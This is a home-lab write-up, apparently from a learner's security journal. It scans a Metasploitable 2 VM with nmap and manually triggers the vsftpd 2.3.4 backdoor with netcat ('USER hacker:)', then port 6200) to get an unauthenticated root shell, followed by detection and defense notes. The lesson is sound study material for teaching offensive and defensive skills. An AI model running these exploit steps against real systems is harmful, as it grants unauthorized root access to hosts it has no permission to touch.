# Lesson 02: Nmap recon and vsftpd 2.3.4 backdoor exploit

**Date:** 2026-12-09 / 2026-12-10  
**Difficulty:** Beginner  
**VMs used:** LAB-ATK-Kali (10.10.10.10), LAB-TGT-META2 (10.10.10.20)

## Objective
Enumerate the services running on the Metasploitable 2 target with nmap, then take a critical finding from the scan and exploit it to gain a root shell. This is the first attack in the lab and shows the path from "what is listening?" to full compromise.

## Tools
| Tool | Purpose |
|------|---------|
| nmap | Port and service/version discovery |
| netcat (`nc`) | Manual connection to the FTP service and the backdoor shell |
| `ip addr` / `ping` | Set the lab IP on Kali and confirm connectivity |

## Setup / starting state
- Snapshot restored before starting: `baseline` on both VMs.
- Kali's internet adapter (Adapter 1 / `eth0`) **disconnected** in VirtualBox (Devices > Network) so the lab stays isolated during the attack.
- Kali's lab adapter is `eth1` on the internal network `lab-net`.

## Steps

### 1. Isolate the attacker
Disconnected Kali's Adapter 1 (`eth0`, the NAT/internet adapter) from **Devices > Network** in the running VM, leaving only the internal `lab-net` adapter (`eth1`) active. This keeps the attack entirely inside the lab.

### 2. Fix the lab IP so the target is reachable
The first nmap attempt failed:
```
setup_target: failed to determine route to 10.10.10.20
```
The cause: `eth1` was UP but had no IP address, so Kali had no route onto the `10.10.10.0/24` lab network. I assigned the static lab IP directly:
```bash
sudo ip addr add 10.10.10.10/24 dev eth1
```
> `nmcli con up lab-net` hung on this network (no router, so it waits on IPv6 auto-config that never completes), so I used the direct `ip addr add` instead. This is **temporary** and resets on reboot. The permanent fix is to set the address in the connection profile (see Lesson 01), so it comes back automatically.

### 3. Confirm connectivity
```bash
ping -c 3 10.10.10.20
```
Replies received, so Kali can now reach the target.

### 4. Service / version scan
```bash
nmap -n -sV 10.10.10.20
```
The `-n` flag (no DNS resolution) was required because this offline nmap build crashes on DNS lookups:
```
massdns.cc:763 ... Assertion `new_reqs.empty()' failed
```
With `-n` the scan ran cleanly.

![Nmap scan results](screenshots/nmap-scan-results.png)

### 5. Scan results — 23 open ports
```
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 2.3.4
22/tcp   open  ssh         OpenSSH 4.7p1
23/tcp   open  telnet      Linux telnetd
25/tcp   open  smtp        Postfix smtpd
53/tcp   open  domain      ISC BIND 9.4.2
80/tcp   open  http        Apache httpd 2.2.8
111/tcp  open  rpcbind
139/tcp  open  netbios-ssn Samba smbd 3.x
445/tcp  open  netbios-ssn Samba smbd 3.x
512/tcp  open  exec        netkit-rsh rexecd
513/tcp  open  login       rlogin
514/tcp  open  shell       rsh
1099/tcp open  java-rmi    GNU Classpath grmiregistry
1524/tcp open  bindshell   Metasploitable root shell
2049/tcp open  nfs
2121/tcp open  ftp         ProFTPD 1.3.1
3306/tcp open  mysql       MySQL 5.0.51a
5432/tcp open  postgresql  PostgreSQL DB 8.3
5900/tcp open  vnc         VNC (protocol 3.3)
6000/tcp open  X11
6667/tcp open  irc         UnrealIRCd
8009/tcp open  ajp13       Apache Jserv
8180/tcp open  http        Apache Tomcat/Coyote JSP engine 1.1
```

### 6. Exploit the vsftpd 2.3.4 backdoor (manual)
vsftpd 2.3.4 shipped with a backdoor: a username ending in `:)` triggers it and opens a root shell on TCP port 6200. I did this by hand rather than with Metasploit, because the Metasploit module defaulted to a reverse payload needing `LHOST` and this build lacked `cmd/unix/interact` — the manual method was clearer and more reliable here.

**Terminal 1** — trigger the backdoor on the FTP port:
```bash
nc 10.10.10.20 21
USER hacker:)
PASS please
```
The `:)` smiley in the username is what trips the backdoor. It then starts listening on port 6200.

**Terminal 2** — connect to the backdoor shell:
```bash
nc 10.10.10.20 6200
whoami      # root
id          # uid=0(root) gid=0(root)
hostname    # metasploitable
```
I had a root shell on the target with no password.

![Root shell on the target](screenshots/Root shell.png)

## Findings
The scan exposed a large, outdated attack surface, and one finding gave immediate root.

| Finding | Severity | Evidence |
|---------|----------|----------|
| vsftpd 2.3.4 backdoor gives an unauthenticated root shell on port 6200 | Critical | Root shell screenshot |
| Unencrypted remote access: telnet (23) and rsh/rexec/rlogin (512/513/514) send credentials in clear text | High | nmap scan |
| Open bindshell on 1524 (`Metasploitable root shell`) — direct root with no exploit needed | High | nmap scan |
| Outdated Samba 3.x (139/445) — known remote code execution vulnerabilities | High | nmap scan |
| Database and service ports exposed with default/weak credentials (MySQL 3306, PostgreSQL 5432, VNC 5900) | High | nmap scan |

## Detection and defense
- **What logs or alerts showed it?** Nothing yet — no monitoring is deployed in this lesson. The attack was invisible to the defender.
- **What was missed, and why?** The FTP connection and the sudden new listener on port 6200 would both be clear signals, but there was no SIEM to catch them.
- **How to prevent it:** Patch or remove outdated services. The vsftpd 2.3.4 backdoor has no CVE — it was a famous supply-chain compromise of the official download — so the defense is removing unused FTP and keeping software current. Disable the clear-text services (telnet, rsh) and close the 1524 bindshell. Firewall off database ports from untrusted hosts.
- **Detection rule written or tuned:** None yet. In a later lesson I will add Wazuh (10.10.10.50) and write a rule to flag the inbound FTP connection followed by a new listener on 6200, which is the signature of this backdoor being triggered.

## MITRE ATT&CK mapping
| Tactic | Technique | ID |
|--------|-----------|----|
| Reconnaissance | Active Scanning | T1595 |
| Initial Access | Exploit Public-Facing Application | T1190 |

## Troubleshooting
| Problem | Cause | Fix |
|---------|-------|-----|
| nmap: `setup_target: failed to determine route to 10.10.10.20` | `eth1` was UP but had no IP, so there was no route onto the lab subnet | `sudo ip addr add 10.10.10.10/24 dev eth1` |
| `nmcli con up lab-net` hung | No router on the internal network, so it waited on IPv6 auto-config that never completes | Used the direct `ip addr add` instead (temporary; set it in the connection profile for a permanent fix) |
| nmap crashed: `massdns.cc:763 ... Assertion 'new_reqs.empty()' failed` | DNS-lookup bug in this nmap build when running offline | Added `-n` to skip DNS resolution |

## Lessons learned
- Isolated lab networks have no DHCP, so the attacker needs a manual static IP too — a missing IP on `eth1` is what broke the first scan, not nmap itself.
- Keep `-n` handy for offline scans; DNS resolution is pointless with no resolver and can break the tool.
- Identifying the exact service **version** is what turns a scan into an exploit. "Port 21 open" is noise; "vsftpd 2.3.4" is a root shell.

## Cleanup
- [ ] Restore `baseline` snapshot on the Metasploitable target (it was compromised).
- [ ] Reconnect Kali's internet adapter only if needed for updates.

## References
- vsftpd 2.3.4 backdoor background: https://www.rapid7.com/db/modules/exploit/unix/ftp/vsftpd_234_backdoor/
- Metasploitable 2 exploitation guide: https://docs.rapid7.com/metasploit/metasploitable-2/
- MITRE ATT&CK: https://attack.mitre.org/
